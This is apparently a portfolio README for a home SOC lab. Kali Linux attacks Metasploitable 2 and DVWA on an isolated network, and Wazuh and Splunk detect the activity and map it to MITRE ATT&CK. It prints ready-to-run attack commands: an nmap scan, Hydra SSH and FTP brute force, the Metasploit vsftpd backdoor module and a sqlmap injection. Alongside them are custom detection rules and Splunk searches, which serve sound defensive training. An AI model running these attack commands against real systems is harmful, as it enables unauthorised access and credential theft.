<div align="center">

# Home SOC Lab: Attack Simulation and Detection

**A working Security Operations Center built on a laptop: five real attacks from Kali Linux, detected by Wazuh, analysed in Splunk, and mapped to MITRE ATT&CK.**

![Wazuh](https://img.shields.io/badge/SIEM-Wazuh_4.7-1565c0?style=flat-square)
![Splunk](https://img.shields.io/badge/SIEM-Splunk_Enterprise-000000?style=flat-square&logo=splunk&logoColor=white)
![Kali](https://img.shields.io/badge/Attacker-Kali_Linux-557C94?style=flat-square&logo=kalilinux&logoColor=white)
![Metasploit](https://img.shields.io/badge/Exploit-Metasploit-2596CD?style=flat-square)
![MITRE](https://img.shields.io/badge/Mapped_to-MITRE_ATT%26CK-E20000?style=flat-square)
![VirtualBox](https://img.shields.io/badge/Lab-VirtualBox-183A61?style=flat-square&logo=virtualbox&logoColor=white)

</div>

---

## At a glance

| | |
|---|---|
| **Goal** | Practise the full blue-team loop: attack → log → detect → alert → investigate → document |
| **SIEM stack** | Wazuh 4.7 (manager + agents) forwarding to Splunk Enterprise over syslog |
| **Attacker / target** | Kali Linux → Metasploitable 2 (with DVWA) |
| **Attacks simulated** | 5 (scan, SSH brute force, vsftpd backdoor, SQL injection, FTP brute force) |
| **Detection content** | 4 custom Wazuh rules + a 5-panel Splunk dashboard |
| **Volume** | 660+ Wazuh alerts from the port scan alone; 580+ events indexed in Splunk |

## Network topology

```
┌───────────────── VirtualBox host-only network 192.168.56.0/24 ─────────────────┐
│                                                                                 │
│   Kali Linux (attacker)            ───── attacks ─────►   Metasploitable 2      │
│   192.168.56.101                                          192.168.56.104        │
│                                                                  │ logs         │
│                                                                  ▼              │
│   Splunk Enterprise  ◄──── syslog forward ────  Wazuh Manager (Ubuntu 22.04)    │
│   192.168.56.11                                 192.168.56.10                   │
│                                                        ▲                        │
│                                     Windows 11 host — Wazuh agent 192.168.56.1  │
└─────────────────────────────────────────────────────────────────────────────────┘
```

| VM | IP | Role |
|---|---|---|
| Kali Linux | 192.168.56.101 | Attacker |
| Metasploitable 2 + DVWA | 192.168.56.104 | Vulnerable target |
| Wazuh Manager (Ubuntu 22.04) | 192.168.56.10 | SIEM and alert engine |
| Splunk Enterprise (Ubuntu 22.04) | 192.168.56.11 | Log analysis and dashboards |
| Windows 11 host | 192.168.56.1 | Wazuh agent |

<p align="center">
  <img src="06-kali-vm.png" width="45%" alt="Kali Linux VM"/>
  <img src="07-metasploitable-vm.png" width="45%" alt="Metasploitable 2 VM"/>
</p>

---

## Attack simulations

| # | Attack | Tool | MITRE ATT&CK | Detected by |
|---|---|---|---|---|
| 1 | Network port scan | Nmap `-sS` | [T1046](https://attack.mitre.org/techniques/T1046/) Network Service Discovery | Rule 100002 + 660+ alerts |
| 2 | SSH brute force | Hydra | [T1110.001](https://attack.mitre.org/techniques/T1110/001/) Password Guessing | Rule 100001 |
| 3 | vsftpd 2.3.4 backdoor → root shell | Metasploit | [T1190](https://attack.mitre.org/techniques/T1190/) Exploit Public-Facing Application | Rule 100004 (root login) |
| 4 | SQL injection on DVWA | SQLMap | [T1190](https://attack.mitre.org/techniques/T1190/) Exploit Public-Facing Application | Web attack events |
| 5 | FTP brute force | Hydra | [T1110.001](https://attack.mitre.org/techniques/T1110/001/) Password Guessing | Rule 100003 |

<details>
<summary><b>1. Nmap port scan</b></summary>

```bash
nmap -sS 192.168.56.104
```
Found FTP (21), SSH (22), HTTP (80) and many legacy services. Wazuh raised 660+ alerts for the scan.

<p align="center"><img src="01-nmap-kali.png" width="48%"/> <img src="02-nmap-wazuh.png" width="48%"/></p>
</details>

<details>
<summary><b>2. Hydra SSH brute force</b></summary>

```bash
hydra -l msfadmin -P /tmp/shortlist.txt ssh://192.168.56.104 -t 4 -V
```
Credentials recovered. Wazuh logged each authentication failure with the Kali source IP, and the custom rule escalated it to a level 10 alert.

<p align="center"><img src="03-hydra-kali.png" width="48%"/> <img src="04-hydra-success.png" width="48%"/></p>
</details>

<details>
<summary><b>3. Metasploit vsftpd 2.3.4 backdoor</b></summary>

```bash
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.104
run
```
Root shell obtained (`uid=0(root)`), which triggered the level 12 root-login rule.

<p align="center"><img src="05-metasploit-shell.png" width="70%"/></p>
</details>

<details>
<summary><b>4. SQLMap SQL injection (DVWA)</b></summary>

```bash
sqlmap -u 'http://192.168.56.104/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit' \
  --cookie='security=low;PHPSESSID=<session>' --dbs --batch
```
Enumerated 7 databases: `dvwa`, `information_schema`, `metasploit`, `mysql`, `owasp10`, `tikiwiki`, `tikiwiki195`.

<p align="center"><img src="07-sqlmap-kali.png" width="70%"/></p>
</details>

<details>
<summary><b>5. Hydra FTP brute force</b></summary>

```bash
hydra -l admin -P /tmp/shortlist.txt ftp://192.168.56.104 -V
```
Flagged by custom rule 100003.

<p align="center"><img src="09-ftp-brute-wazuh.png" width="70%"/></p>
</details>

---

## Detection engineering: custom Wazuh rules

`/var/ossec/etc/rules/local_rules.xml`

```xml
<group name="local,syslog,sshd,">

  <rule id="100001" level="10">
    <if_sid>5716</if_sid>
    <description>SSH Brute Force Attack Detected</description>
  </rule>

  <rule id="100002" level="8">
    <if_sid>533</if_sid>
    <description>Port Scan Detected</description>
  </rule>

  <rule id="100003" level="10">
    <if_sid>11100</if_sid>
    <description>FTP Brute Force Detected</description>
  </rule>

  <rule id="100004" level="12">
    <if_sid>5501</if_sid>
    <description>Root Login Detected</description>
  </rule>

</group>
```

<p align="center"><img src="08-custom-rules.png" width="70%" alt="Custom rules in Wazuh"/></p>

---

## Splunk: log analysis and dashboard

Wazuh alerts are forwarded to Splunk over syslog and indexed under `index=wazuh` (580+ events).

| Panel | Purpose |
|---|---|
| Top 10 security alerts | Most frequent alert types |
| Alert levels over time | Severity trend over 24 hours |
| Top source IPs | Most active attacker addresses |
| Top rule IDs | Which detections fire most |
| High-severity alerts | Count of level 10+ alerts |

Example searches:

```spl
index=wazuh rule.level>=10 | stats count by rule.description, data.srcip | sort -count
index=wazuh | timechart span=1h count by rule.level
```

<p align="center">
  <img src="screenshots02-splunk-home.png" width="48%" alt="Splunk home"/>
  <img src="03-wazuh-splunk-connected.png" width="48%" alt="Wazuh connected to Splunk"/>
</p>
<p align="center">
  <img src="09-splunk-dashboard.png" width="48%" alt="Splunk dashboard"/>
  <img src="Image%2011%20%E2%80%94%20Splunk%20Audit%20Trail.png" width="48%" alt="Splunk audit trail"/>
</p>
<p align="center"><img src="05-windows-agent-active.png" width="60%" alt="Windows Wazuh agent active"/></p>

---

## What I learned

- **Tuning matters.** A single Nmap scan produced 660+ alerts; without grouping and custom rules, a real analyst would drown. Rule levels and correlation are what make alerts actionable.
- **Default rules see the event, custom rules tell the story.** Built-in SIDs fired on each failed login; the custom parent rules turned them into one clear "brute force" alert.
- **Two SIEMs, two jobs.** Wazuh was best for host-level detection; Splunk was faster for hunting and building dashboards across the same data.

## Skills demonstrated

SIEM deployment (Wazuh, Splunk) · log forwarding pipelines · custom detection rules · alert triage · SPL searches and dashboards · penetration testing (Nmap, Hydra, Metasploit, SQLMap) · MITRE ATT&CK mapping · lab network design

## Next steps

- Add Sysmon on a Windows victim and detect credential dumping (T1003)
- Write Sigma versions of the custom rules
- Automate alert enrichment with [ThreatIQ](https://github.com/rajul97/ThreatIQ)

## Ethical use

Every attack in this repository ran inside an isolated host-only network against intentionally vulnerable machines that I own.

---

<div align="center">

**[Rajul Gupta](https://github.com/rajul97)** · SOC Analyst · London · [LinkedIn](https://linkedin.com/in/rajul-gupta-5b87a0188/)

</div>
